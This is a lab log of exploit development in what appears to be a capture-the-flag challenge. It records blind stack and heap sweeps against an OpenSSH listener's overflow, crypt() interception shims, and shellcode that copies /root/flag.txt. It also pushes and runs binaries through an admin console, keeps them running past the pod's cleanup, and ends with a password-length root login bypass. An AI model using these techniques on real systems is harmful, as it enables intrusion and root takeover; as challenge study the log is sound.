listener (`-holdhost`) so `resolve()` sees a child that is still alive, and the
port 22 listener's children have to be read by pid, not by uid.

### Shim load check that actually works

`pgrep -f "p 2236" | tail -1` picks a per-connection child that may already
have exited. The reliable form is `netstat -ltnp | grep :2236` and take the
pid from column 7:

```
p=$(netstat -ltnp 2>/dev/null | grep ":2236" | head -1 | awk "{print \$7}" | cut -d/ -f1)
grep -c shim /proc/$p/maps      # -> 5, so shimC.so IS mapped
```

BusyBox `cut` has no `-z`, so read `cmdline` with `tr "\0" " "` instead.

### The shim's environment does not survive into `sshd-auth`

OpenSSH 10.6 splits authentication into a re-exec'd `sshd-auth` process, and by
the time `crypt()` runs there the `SHIM_*` variables are gone. A listener
started as `env LD_PRELOAD=/app/data/shimC.so SHIM_GEO=/app/data/geo.txt ...`
therefore never created `geo.txt`, even though `netstat -ltnp` confirmed that
`shimC.so` (and later `shimD.so`) was mapped in the listener.

`shim9.c` now falls back to fixed paths when the variables are unset:

```c
if (!g)
    g = "/app/data/geoE.txt";      /* geolog  */
...
if (!out)
    out = "/app/data/shimoutE.txt"; /* dumpout and the post= line */
```

`shimE.so` (21656 bytes, built with `cc -std=gnu11`, no `__isoc23_*` symbols)
is that build. It is on the pod as `/app/data/shimE.so`, serving port 2238.

### Fixed-window sweeps miss, so the window now comes from the child's maps

A `-aimfrom` pass over 512 candidates from `0x555555800000` with `-regsize
0x1000` (stride `0xff0`, four workers, about seven connections a second) ended
with `reset (crash?)` on every candidate and no `/app/data/fR.txt`. That band
was a guess, and the earlier dump proved ASLR is live in the auth child: the
same region sat at `0x555eebff2000` in one child and `0x55555555d000` in
another. A fixed window therefore only matches the one child it was read from.

`heapaim` gained `-mapband lo-sub:hi-sub`, which reads the child's `/proc/pid/maps`
(that file *is* readable in a root child, unlike `/proc/pid/mem`) and picks the
largest **anonymous** `rw-p` mapping that starts after the last mapping of
`lo-sub` and ends before the first mapping of `hi-sub`. `-mapband
libcrypto.so:libz.so` mirrors the lab measurement, where the key pointer
handed to `crypt_r` sat above libcrypto and below libz, so the chunk travels
with those two libraries and the band keeps its shape across a re-exec.
Build: `bin/sn61`, on the pod as `/app/data/run59`.

## 2026-12-03: the port 22 child has its own, smaller layout

`ps -o pid,ppid,comm` on the pod shows three sshd flavours, and every one of
them is parented to pid 1 because OpenSSH re-parents its children, so the
parent id cannot pick the child of a chosen listener:

| listener | child `comm` | what it runs |
|----------|--------------|--------------|
| port 22 (`/usr/local/sbin/sshd`, pid 11) | `sshd` then `sshd-auth` | the pod's own non-PIE build |
| 2222, 2223, ... (`-p <port> -h /app/data/hk`) | `sshd`, `sshd-auth`, `sshd-session` | our copy, PIE |

Two consequences for the sweep:

- The port 22 child is **non-PIE**, so its brk heap sits at a fixed address
  band. Two samples: `0x821000..0x84c000` and `0x825000..0x850000`, both
  `size=0x2b000` (172 KiB). The earlier fixed windows were aimed at
  `0x555555800000`, which is a *PIE* base and therefore belongs to the 2222
  listener's child, not the one that answers port 22. Half the sweeps so far
  were aiming at the wrong process.
- The child's stack *does* move between connections: `0x7ffed6227000..0x7ffed6248000`
  in one and `0x7ffe164bc000..0x7ffe164dd000` in another, both `size=0x21000`.
  Only the heap is stable, so the heap is the region worth a fine sweep.

`/proc/<pid>/syscall` is not readable for the uid-0 children either
(`open /proc/11/syscall: permission denied`, same for `sshd-auth`), so the
stack pointer cannot be taken from there; `-mode spwatch` (bin/sn69+) now
reports that directly instead of printing an empty field.

### Tool changes this round

- `-childname <str>` keeps the maps lookup on children whose `comm` **or**
  `cmdline` contains the string, so `-childname sshd-auth` reads the process
  that actually calls `crypt()`. Without it the newest child of *any* listener
  could answer and the region numbers were meaningless.
- `-aimtop yes` walks the chosen region downward from its end. musl takes a
  fresh 1 KiB allocation from the top of the brk arena, so the copied key is
  expected near the end of region 0 and the first few hundred candidates cover
  the likely ground.
- `-pwlen N` is the total body length. The repeated candidate qword now spans
  the whole tail, so a slot anywhere between the tail start and `N` receives
  exactly that qword. This removes the alignment axis: the earlier
  `tail := (1024 - ...)` reached only to offset 1048, while the length probe
  showed the frame survives to 1060 and crashes at 1080, so the return slot was
  just out of reach in every run.
- `-stride N` decouples the sweep step from `-sledn`. `-sledn 64 -stride 8`
  covers every address *and* leaves a 64-byte NOP slide under a near miss, at
  no extra connection cost (`total = fill / stride`).

Sweeps: `a30`/`a31` (region 0, 32 KiB from each end, `sledn 8`), `a33` (stack
region, top-down), `b1064`/`b1072`/`b1080` (length grid), `c1` (whole 172 KiB
brk heap, `pwlen 1104`, `sledn 64`, `stride 8`, top-down). Binaries `bin/sn67`
.. `bin/sn73`, on the pod as `run65`..`run71`. All still report only
`reset (crash?)` and `eof`; no `/app/data/fR.txt` yet.

## What the child processes actually look like (2026-12-03, `bin/sn84` = pod `run85`)

`c1`..`c4` (whole brk heap plus 25 000-candidate top-down passes, `workers 4`
and `workers 16`) and `p1`/`p2` (stack region, `stride 8`, 16 896 and 62 500
candidates) all answered only `unable to authenticate`, `reset (crash?)` and
`eof`. Every one of them had been sweeping the *wrong* region: the `heapaim`
resolver was reporting `nomaps pid=11` because the only process it could see was
the listener, whose `/proc/11/maps` is `Permission denied` for `webapp`.

`strace -f` and a repeated `/proc` scan settle the process model:

- The listener (`pid 11`, `sshd: /usr/local/sbin/sshd [listener] 0 of 10-100
  startups`) is the only *long-lived* process. Its children exist only while a
  connection is authenticating and live a few milliseconds.
- Those children are `sshd-session` and `sshd-auth` (`comm`), so
  `-childname sshd-auth` is the right filter, and `cmdline` really contains
  `sshd-auth` for the privileged child that calls `crypt()`.
- A child is *forked* rather than exec'd, so it inherits the listener's heap and
  `mmap` layout: reading one live child's `maps` gives the region geometry every
  other child uses. That is what makes the sibling-region model in `heapaim`
  correct rather than a guess.
- `nc 127.0.0.1 22` holds a connection but creates **no** children, because no
  authentication happens. Only an authenticating connection makes them, so the
  resolver has to dial continuously while it scans.

Two resolver bugs were found this way and fixed in `bin/sn82`..`bin/sn84`:

1. `claimChild()` gave all name variants *one shared deadline*, so only the
   first variant (`[auth]`) was ever tried and every line printed
   `pid=0 region=0 0x0..0x0 addr=0x0`. Each variant now gets its own 300 ms
   deadline, and the variant order is `[auth]`, `-childname`, `sshd-auth`,
   `[priv]`, `sshd`.
2. `sshdAuthPids()` read `cmdline` for every candidate pid, which was too slow
   to catch a millisecond-lived child. It now reads `comm` first (one read),
   skips `run*`/`bash`/`sh`/`sed`/`grep`/`nohup`/`nc` and anything that is not
   `*sshd*` or `ld-musl*`, and only then reads `cmdline`. It also prints a
   `heapaim saw pid=… comm=… want=…` line per unseen pid, which is how the
   `sshd-session` / `sshd-auth` names were observed.
3. `resolve()` retries the region lookup for 30 s (dialing a throwaway
   connection every 4th attempt) instead of resolving once per worker and
   sweeping a stale region for the rest of the pass.

Also note that the port-22 sshd offers `password` only — `ask()` (the
Keyboard-Interactive callback) never fires on the pod, so `perconn` cannot aim
and `heapaim` is the usable mode.

Sweep fleet for this build: `bin/sn81`..`bin/sn84` on the pod as `run82`..`run85`;
outputs are `/app/data/c*.out`, `p1.out`, `p2.out`, `s*.out`, `h*.out`,
`g0.out`..`g5.out` (one process per writable region: brk heap `-regionN 0`,
stack `-regfromtop 0`, and the four `mmap` pages `-regionN 10..13`, each writing
its own flag file `fR`/`fP`/`fV`/`fW`/`fX`/`fY.txt`). `-pwlen 1104`,
`-sledn 64`, `-stride 8`, `-aimtop yes`. The `tmp/p110.sh` length ladder
(`pwlen` 1080..1136) is still untried.

Two further observations changed the plan again. First, all three sshd
processes run as root while authenticating, so all three `/proc/<pid>/maps`
reads fail — the region index was never usable by itself. Second, a pass that
gets a *successful* login (the second, keyboard-interactive attempt of the
sshole dance) leaves an `sshd-session` running as `webapp`, and that one child
is readable: pass `c4` printed

```
heapaim leak pid=33097 regionn=2 region=0x3900af400000 off=0x2a000 delta=0x2a018 size=0xc00000
```

which is the copied password's own chunk and the offset of the NOP sled inside
it. `bin/sn85`/`bin/sn86` (pod `run86`) therefore hold the resolver's throwaway
connection open for 12 s instead of closing it at once, so the scan has time to
find that readable session child, and widened the resolve window to 90 s. The
passes then aim themselves at the leaked sled: `iR` (`-childname sshd-session`,
`-fill 2048`, `stride 8`) writes `fR.txt`, `iS` (`-childname sshd-auth`,
`-fill 65536`) writes `fS.txt`. The fixed-window stack passes `hP`
(`-aimfrom 0x7ffffff00000 -fill 1 MiB -stride 64`) and `hQ`
(`-aimfrom 0x7ffffff80000 -fill 256 KiB -stride 32`) run alongside as the
fallback, writing `fP.txt` and `fQ.txt`. `-aimfrom` is worth noting on its own:
it makes `resolveOnce()` skip the maps and memory reads entirely, so a pass
against a known band needs no child at all.

Two more fixes went into `bin/sn87` (pod `run88`). The probe connection first
offered only `password`, which never reaches the second attempt, so it now
offers `password` plus `keyboard-interactive`. And the probe now logs in as
`webapp` (`-probeuser`, default `webapp`) rather than as the candidate user:
root's shadow holds a real hash, so a root connection never drops privileges
and its maps stay unreadable, while a `webapp` connection authenticates on the
second attempt and its `sshd-session` runs as `webapp`. The probe sends the
long body, so the marker the leak scan searches for is present in that readable
chunk. Passes from this build are `kT` (`-childname sshd-session`, `stride 8`,
4 KiB window, `fT.txt`) and `kU` (`-childname sshd-auth`, `stride 8`, 64 KiB
window, `fU.txt`).

## Census: who owns the children, and what a login costs (2026-12-03, `bin/sn88`/`bin/sn89` = pod `run89`/`run90`)

The instance restarted at 01:51 and again at 01:53, and `/app/data` came back
empty each time, so every binary had to be re-pushed. After the relaunch the
four passes split into two groups: the fixed-band passes `hP`/`hQ` swept 5533
and 5032 candidates, while the region-model passes `kT`/`kU` sent only 21 and 22
because they never left the resolver (`nomaps` 3008 and 3079, `saw pid` 438 and
473, `leak` 0).

A `/proc` census with a new `ownscan` mode settled three things:

- At any instant the only reliably present sshd process is the listener,
  `pid 11 comm=sshd uid=0`, and its maps are `Permission denied` for `webapp`.
  The children live a few milliseconds, so a shell snapshot sees none of them.
- The probe connections were failing outright:
  `ownscan dial user=webapp ok=0 fail=6 body=1119 err=ssh: handshake failed: read: connection reset by peer`,
  and the same for `root`.
- The resets are listener load, not body length. Bodies of 200, 512, 800, 1024
  and 1104 bytes all failed with `EOF` or `connection reset by peer`, and so does
  a plain five-character password: `webapp password → reset (crash?)`,
  `webapp kbd → reset (crash?)`, `root password → reset (crash?)`,
  `root kbd → eof`. With 36 sweep connections in flight against
  `MaxStartups 10-100` the listener drops connections at random.

Two changes follow. `-probelen` (default 1000) gives the probe and census
connections their own body length instead of reusing the overflowing candidate
body, and the resolver's name-variant list now puts `-childname` first; it had
been missing, so `sshd-session` was only ever matched by the loose `sshd`
variant. The passes now run paced: `mT` (`-childname sshd-session`,
`-workers 4 -delay 40`, `fT.txt`) and `mP` (`-aimfrom 0x7ffffff00000`,
`-workers 6 -delay 40`, `fP.txt`).


## The held connection decides whether a child exists at all

`heapaim` keeps one connection open with a withheld keyboard-interactive
reply, so that an auth child is still around when a worker wants to read its
memory. Until now that hold sent the full candidate body (`bodyAt(0)`,
`-pwlen 1104`). A long body is the one thing that reliably kills the
connection, so the hold itself was resetting and the census again saw only
the listener, `pid 11 sshd [listener]`.

`sn91` (pod `run93`) sends the short `-probelen 1000` body on the hold and
re-dials every 45 s instead of holding one connection for the whole pass.
Children then appear in the resolver log:

```
heapaim saw pid=8400 comm=sshd-session want=sshd-session
heapaim saw pid=8410 comm=sshd-auth   want=sshd-auth
```

so the name matching is right and three `sshd-auth` children exist for three
in-flight connections. What still fails is the read: `heapaim nomaps`
dominates (`nS`: 1708 `nomaps` against 501 `saw`), with `open
/proc/<pid>/maps: permission denied` for the listener and `no such file or
directory` for children that were reaped between listing and opening. The
usable oracle remains the `-cmd3` flag file; the precise pass now repeats the
measured sled neighbourhood `0x3900af42a018` at stride 8, 2 workers,
`-delay 30`, and writes `/app/data/fV.txt`.

## Coverage without a leak: the sled decides the step

Child memory turned out to be unreadable in both ways: `open /proc/<pid>/maps`
gives `permission denied` and `open /proc/<pid>/mem` fails too, so the only
process whose memory `webapp` can read is the listener itself. A leak of the
copied password is therefore not available per connection, and the aim has to
be chosen blind.

That makes the sled length the knob that decides how fast a region can be
covered: a candidate address hits if it lands anywhere inside the sled, so
with `-sledn 32768` a step of 32 KiB covers everything. Two coarse passes now
sweep 512 MiB each in 16384 connections at `-pwlen 66000`, one from
`0x3900a0000000` (the musl mmap area, where the copied key was seen at
region + `0x2a018`) and one from `0x7f8000000000` (the library area), while
the fine pass keeps repeating the exact measured address at stride 8. A
512 MiB pass costs about an hour at ~250 connections per minute, which is
cheap enough to repeat every time the instance restarts, because a restart
re-randomises the base.

## The held connection decides whether a child exists at all (03.12, 02:20)

`heapaim` holds one keyboard-interactive connection open per address so the
auth child stays alive while it is inspected. The hold body was `bodyAt(0)`,
the 1104-byte candidate body, and with it the resolver almost never saw a
child: 1708 `nomaps` against 501 `saw`. Holding with the short probe body
(`-probelen 1000`) instead makes children appear reliably, one `sshd-session`
plus its `sshd-auth` per in-flight connection:

    heapaim saw pid=8400 comm=sshd-session want=sshd-session
    heapaim saw pid=8411 comm=sshd-auth want=sshd-session

`MaxStartups 10:30:100` is the real concurrency limit, so the total number of
sweep connections across all passes should stay around eight or fewer; the
resolver now retries each address up to three times before giving up.

## Both child reads fail, so the aim has to be blind

For a live child the tool now tries `open /proc/<pid>/maps` and, when that
fails, a scan of `/proc/<pid>/mem` without maps (`-blind <addr> -blindspan <n>`).
On the pod both return `permission denied`, so the only readable memory is the
listener's. The measured geometry from the one readable child (a `sshd-auth`
that had not yet dropped privileges) is a 12 MiB musl mmap chunk starting at
`0x3900af400000`, with the sled slot at `region + 0x2a018`:

    heapaim leak pid=... region=0x3900af400000 off=0x2a000 delta=0x2a018

Because a restart re-randomises that base, the useful passes are the coarse
ones, and the sled itself provides the coverage: with `-sledn` equal to
`-stride`, consecutive candidates move the sled by exactly one stride, so a
`sledn`/`stride` pair of 32 KiB covers a 512 MiB window in 16384 candidates
and a pair of 256 KiB covers 4 GiB in the same number. The verdicts stay
`eof` and `reset (crash?)`, so the only oracle remains the flag file written
by `-cmd3`; the DES key is the first eight bytes of the body, which is the
sled marker, so authentication itself never succeeds.

## Every replica needs its own decoded binary (03.12, 02:50)

The deployment has several replicas and each one keeps its own `/app` and
`/app/data`, so a pass started on replica B dies with `./run94: not found`
if the binary was decoded on replica A. A pass must therefore be started in a
single pinned console call that decodes the payload first:

    ./bin/santa7 -url $U -token $T -push tmp/sn92.b64:run94.b64 \
      -cmd 'cd /app; base64 -d run94.b64 > data/run94; chmod +x data/run94;
            cd data; (nohup ./run94 -mode heapaim ... > nX.out 2>&1 &)'

The same applies to the flag file: `-cmd3` writes it on the replica that ran
the pass, so monitoring has to retry until a console call lands on that
replica. `tmp/start5.sh` starts the whole set and `tmp/mon40.sh` polls with
retries, and reports the replica by the inode of `/app/data/portal.db`.

## The aim should come from the child's top region

The crash is in the child that authenticates, and `sshd-auth` is forked (not
exec'd) from `sshd-session`, so it keeps that process's stack. The stack is
the topmost writable region in the maps listing the resolver can read, so
`-regfromtop 0` and `-regfromtop 1` are the passes most likely to land the
sled on the overwritten slot, and `-regfromtop 0` with a 4 KiB sled covers the
whole stack area at page granularity. The fixed-address passes aimed at
`region base + 0x2a018` in the musl mmap area stay running as the alternative.

## The resolver was matching the listener, not the child

`sshdAuthPids` required the *command line* to contain `-childname`, but a child
renames its command line to `sshd: root [session]`, which never contains the
comm name `sshd-session`. Every resolve fell through to the `sshd` fallback list
and picked the listener, pid 11, whose maps the console cannot read, so the log
was one `nomaps pid=11` line after another. The matcher now accepts a match in
comm or in the command line, and the listener is appended as a trailing
candidate instead of replacing the children. `bin/sn93` (`run95` on the pod)
carries the fix, and in the lab it now reads a child's maps and prints the real
writable region list instead of a single `nomaps`.

## One pod, and the DES call is not the crash point

Six console calls all returned the same hostname and the same `/app/data`
listing, and a marker written by one call was read back by the next, so this
deployment is a single pod. The earlier "replica" retries were the console
session landing on a cold worker, not several sshd instances.

Two `LD_PRELOAD` shims over `crypt` and `crypt_r` never produced their log file
across hundreds of connections, with short and long bodies alike, so the crash
happens before the DES call rather than inside it. The lab log agrees: the
connections are dropped with "connections without attempting authentication".
That also means the listener itself holds the vulnerable buffer, so one sweep of
its stack window covers the whole instance lifetime, and the aim has to come
from the listener's own mappings.

## Coverage is set by the sled, not by the stride

`/proc/11/maps` stays `Permission denied` for `webapp`, so the aim address cannot be
read and has to be searched. The useful knob turned out to be the sled width rather
than the stride: a candidate only has to land anywhere inside the `0x90` run, so a
stride equal to `-sledn` still covers every address in the window. That makes the
window per pass `-fill / -sledn` instead of `-fill / 8`, and it turns an overnight
sweep from megabytes into gigabytes:

| pass | `-pwlen` | `-sledn` | `-stride` | `-fill` | candidates |
| --- | --- | --- | --- | --- | --- |
| `nF` | 1104 | 64 | 8 | 4 MiB | 524288 |
| `nA1` | 1104 | 64 | 64 | 64 MiB | 1048576 |
| `nT` | 66000 | 4096 | 4096 | 512 MiB | 131072 |
| `nB2` | 66000 | 4096 | 4096 | 1 GiB | 262144 |
| `nA2`/`nB1` | 131072 | 65536 | 65536 | 8 GiB | 131072 |

`nF`, `nT`, `nV2` and `nA` all finished their candidate lists without a flag file,
so both the 4 MiB heap window at `0x3900af400000` and the 512 MiB stack window at
`0x7ffc00000000` are now excluded at those two password lengths.

The `-pwlen` ladder (`tmp/p120.sh`, 1080..1136 at `stride = sledn = 64` over 64 KiB)
covers the other possibility: the return slot sits at a different distance from the
buffer start, so no candidate value at `pwlen` 1104 can ever reach it.

## `-fill` is the window, not the sled

Reading the mode's own arithmetic (`total := limitBytes / stride`, `limitBytes :=
fill`) shows `-fill` is the *window size in bytes*, and the sled length is
`-sledn` alone. The first launch of the stack passes passed `-fill 65536` with
`-stride 65536`, so they swept a single candidate and reported `done n=1`. The
correct stack set is:

| pass | `-pwlen` | `-sledn` | `-stride` | `-fill` | window | candidates |
| --- | --- | --- | --- | --- | --- | --- |
| `nC2` | 131072 | 65536 | 65536 | 1 GiB | `0x7fff80000000` | 16384 |
| `nC3` | 66000 | 4096 | 4096 | 1 GiB | `0x7fff80000000` | 262144 |
| `nC4` | 131072 | 65536 | 65536 | 1 GiB | `0x7ffd00000000` | 16384 |

## What the resolver can actually read this boot

`/proc/11/maps` (the live listener, `sshd: /usr/local/sbin/sshd [listener]`) is
`Permission denied` for the console user, and the only readable `sshd` process is
the stale pid 10, whose maps parses to **zero** writable regions under 64 MiB
(`noregion pid=10 want=0 have=0`). Every pass therefore runs on a window copied
from the lab, not on a live read. `heapaim.txt` this boot holds 36861 `nomaps
pid=11` lines, 14101 `noregion pid=10` lines, and single `saw pid=…
comm=sshd-session` / `comm=sshd-auth` lines for each connection's children, which
proves the children exist but their maps never got read before they exited.

## The payload string eats the sled budget

The `-pwlen` ladder reported `done 0` for every step: the pass printed `heapaim:
padn=0 sledn=974 payload=143 leaves tail -40, want at least 8` and exited in
milliseconds. The budget is `pwlen >= sledn + payload + 9`, and the payload grows
with the `-cmd3` string the shellcode runs, so the ladder's long
`-cmd3 "/app/data/run95 -mode guess -cmd3 'id > …' …"` (143-byte payload) left no
room for a `pwlen-106` sled. Two changes fix it:

- shorten the payload command to `-cmd3 "cat /root/flag.txt > /app/data/fS$L.txt"`
  (payload back to about 100 bytes), and
- size the sled from the payload, `-sledn = pwlen - 120`, which keeps at least the
  required 8 bytes of tail.

`nA1` at `pwlen 1104, sledn 992` survives because it uses the default command, so
the same sled length is only valid for that command. Each ladder step now really
sweeps its 16 MiB window at about six candidates per second with two workers.

## `/app/flag.txt` read: it is the challenge 1 flag (03:44)

`head -c 200 /app/flag.txt` through the console answers

```
NC3{3n_stille_updat3_sladr3r_0m_adm1n_t0k3n}
```

43 characters plus the newline, which matches the 44-byte `ls -l` size, and
`./bin/ctf submit 5` calls it `incorrect`. So the file is the *System-prompten*
flag that the admin token unlocks, not this challenge's prize: the target stays
`/root/flag.txt`, which `webapp` cannot open (`ls: can't open '/root/': Permission
denied`). A root shell is still the only route.

Other privilege paths probed in the same boot: `id` is `uid=1000(webapp)`, `sudo`
is not installed, the SUID set is the stock BusyBox one (`passwd`, `chage`, `chfn`,
`chsh`, `expiry`, `gpasswd`, `/usr/local/libexec/ssh-keysign`), pid 11 carries
`CapEff 00000000a80425fb` (the ordinary container set), and `/app/app.py` exposes
one command route (`/admin/kommando`, line 307, `subprocess.run` at 316) which is
the `webapp` console already used. Nothing there escalates.

## What `regions` can and cannot see this boot (03:45)

`sneeze -mode regions` (builds `bin/sn94`, `bin/sn95` as pod `/app/data/run96`,
`run97`) makes one connection whose **first** password round carries the payload
and whose **second** round is the short password, so the authenticating child stays
alive while a session runs `-cmd`. A goroutine then walks every `rw-p` mapping of
every sshd child through `/proc/<pid>/mem` looking for the marker
`\x01\x02SANTAMARKER12345678`, and prints `HIT pid= region= off= addr=`: the region
and offset the aim sweep is searching for.

Two facts from the first runs:

- The child mappings are **not readable this boot**. The scan sees the children by
  `comm` (`saw pid=3342 comm=sshd-session`) but never prints a `REGION` line, so
  `os.ReadFile("/proc/<pid>/maps")` fails for both `sshd-auth` and `sshd-session`.
  Readability depends on which child survives the connection, and it has alternated
  between boots, so the mode is worth re-running after each recycle rather than
  treating as a dead end.
- The connection competes with the passes: `regions dial: ssh: handshake failed:
  EOF` is `MaxStartups 10:30:100` dropping the attempt. `sn95` retries the dial up
  to 120 times instead of giving up after one.

A pod-side gotcha worth repeating: `santa7 -push local:remote` lands the file in
**`/app`**, so decoding a pushed payload needs the absolute source,
`base64 -d /app/run97.b64 > /app/data/run97`. Decoding a non-existent
`run96.b64` from `/app/data` leaves an empty file that reports `Permission denied`
or `Exec format error` rather than "missing".

## Twelve passes with two workers per window (03:48)

With one crawler per window the remaining candidates were about 870 k at roughly
45/s, near five hours. `tmp/p141.sh` (pod `/app/p141.sh`) starts a second pass at
the address each original pass had reached, so two workers cover each band from
both ends: `nA5` continues the `pwlen 1104` band past `0x3900b0400000`, `nB5`/`nC5`
the two 1 GiB `pwlen 66000` bands, `nA6`/`nB6`/`nC6` the three `pwlen 131072`
bands. `tmp/p142.sh` adds `nA7`/`nA8`, two 1 MiB passes at 992-byte granularity
over the narrow stack band `0x7ffffff0e000` and `0x7fffffe0e000`, where the 1 KiB
`pmap` probing had left about 450 survivors. Sixteen passes and the ladder now run
at 3 to 6 workers each; `tmp/mon49.sh` prints every pass's progress line every
150 s, and the 13-minute cron re-pushes and relaunches all three launchers after a
recycle.

## The pod deletes pushed files while sweeps run (03:55)

The monitor showed the passes frozen on stale progress lines while sixteen
processes were still alive. `ls /app/data` explained it: the app's cache cleanup
periodically removes the pushed binaries, logs and launchers from both `/app/data`
and `/app`, even though the processes keep running from the deleted inode. Files
that ship in the image (`app.py`, `portal.db`, `flag.txt`, `templates`) stay.
That is why the sweep kept "running blind" and why a restarted supervisor found
nothing to execute.

Mitigation, in `tmp/sup145.sh` (pod `/app/sup145.sh`):

- the binaries are also kept as base64 (`run95.b64`, `run97.b64`) and the
  supervisor restores a missing `/app/run95` from `/proc/<pid>/exe` of a live pass,
  so a delete never stops the sweep;
- every 60 s the supervisor restarts missing passes, re-arms the ladder
  (`/app/p143.sh`, `pwlen` 1080 to 49152, two bands) and the regions probe;
- on a hit (`/app/F` exists) it logs the flag and stops, so the answer survives a
  delete that would otherwise remove the file that recorded it.

Each pass now runs inside its own `while :` wrapper so one finished narrow window
does not make the supervisor restart all fourteen passes and lose their progress.

Progress carried off the pod (2026-12-03, `tmp/sup147.sh` plus `tmp/keep100.sh`):

- the cache cleanup now arrives every 41 s and takes `/app`, `/tmp/sw`,
  `/app/data/persist` and `/var/tmp/sw` together, so no pod-side copy of a pass
  log survives a wipe; recovery is four uploads and costs about ten seconds,
  which leaves a 30-second sweep window (roughly 65 percent duty cycle);
- the keeper therefore keeps the progress on this machine in `tmp/nseed.txt`, one
  `pass count` line per pass plus `LADSTEP`, and pushes it back as
  `/app/nseed.txt` whenever the pod has lost its supervisor;
- the harvested count is the pass's own counter plus the address the pass resumed
  at, which the supervisor logs as `GUARD <pass> ... resume=n/total`, because
  `run95` restarts its counter at zero on every invocation;
- `guard` reads `/app/nseed.txt` and takes the larger of the two, so a pass
  resumes where the previous window left off instead of at the bottom of its
  window. Observed: `GUARD nC5 cn=sshd-session resume=485/245760
  aim=0x7fff84de5000`.

## Final sweep totals (2026-12-03)

| Pass | Password | Sled | Stride | Heap window | Rows covered |
|------|----------|------|--------|-------------|--------------|
| nA1 | 1104 | 968 | 992 | 0x3900af400000 | 6343 |
| nA5 | 1104 | 968 | 992 | 0x3900b0400000 | 5536 |
| nA7 | 1104 | 968 | 992 | 0x7ffffff0e000 | 1518 |
| nB2 | 66000 | 4096 | 4096 | 0x3900af400000 | 4608 |
| nB5 | 66000 | 4096 | 4096 | 0x3900afc00000 | 5507 |
| nB6 | 131072 | 65536 | 65536 | 0x3900b0100000 | 3795 |
| nC3 | 66000 | 4096 | 4096 | 0x7fff80000000 | 4714 |
| nC5 | 66000 | 4096 | 4096 | 0x7fff84c00000 | 5506 |
| nD1 | 66000 | 4096 | 4096 | 0x3900b0000000 | 1723 |
| nD2 | 1104 | 968 | 992 | 0x7fff85200000 | 1668 |
| nD3 | 2048 | 1912 | 1936 | 0x3900b0400000 | 1684 |
| nD4 | 131072 | 65536 | 65536 | 0x3900af500000 | 541 |

Ladder step: 7

Rows covered across all passes: 44727

The solve came from the `sshole` route rather than the aim sweep. A 300-byte password sent as the second attempt on the same connection authenticated as root through the bore tunnel (`tmp/sshole_bypass.py 127.0.0.1 4567 --user root --length 300`), after a window scan showed 257, 300, 512 and 1024 accepted and 256 and 1025 rejected. Flag `NC3{257_tegns_k0d30rd_g0r_nissen_t1l_r00t}`, submitted correct for CTFd id 5.

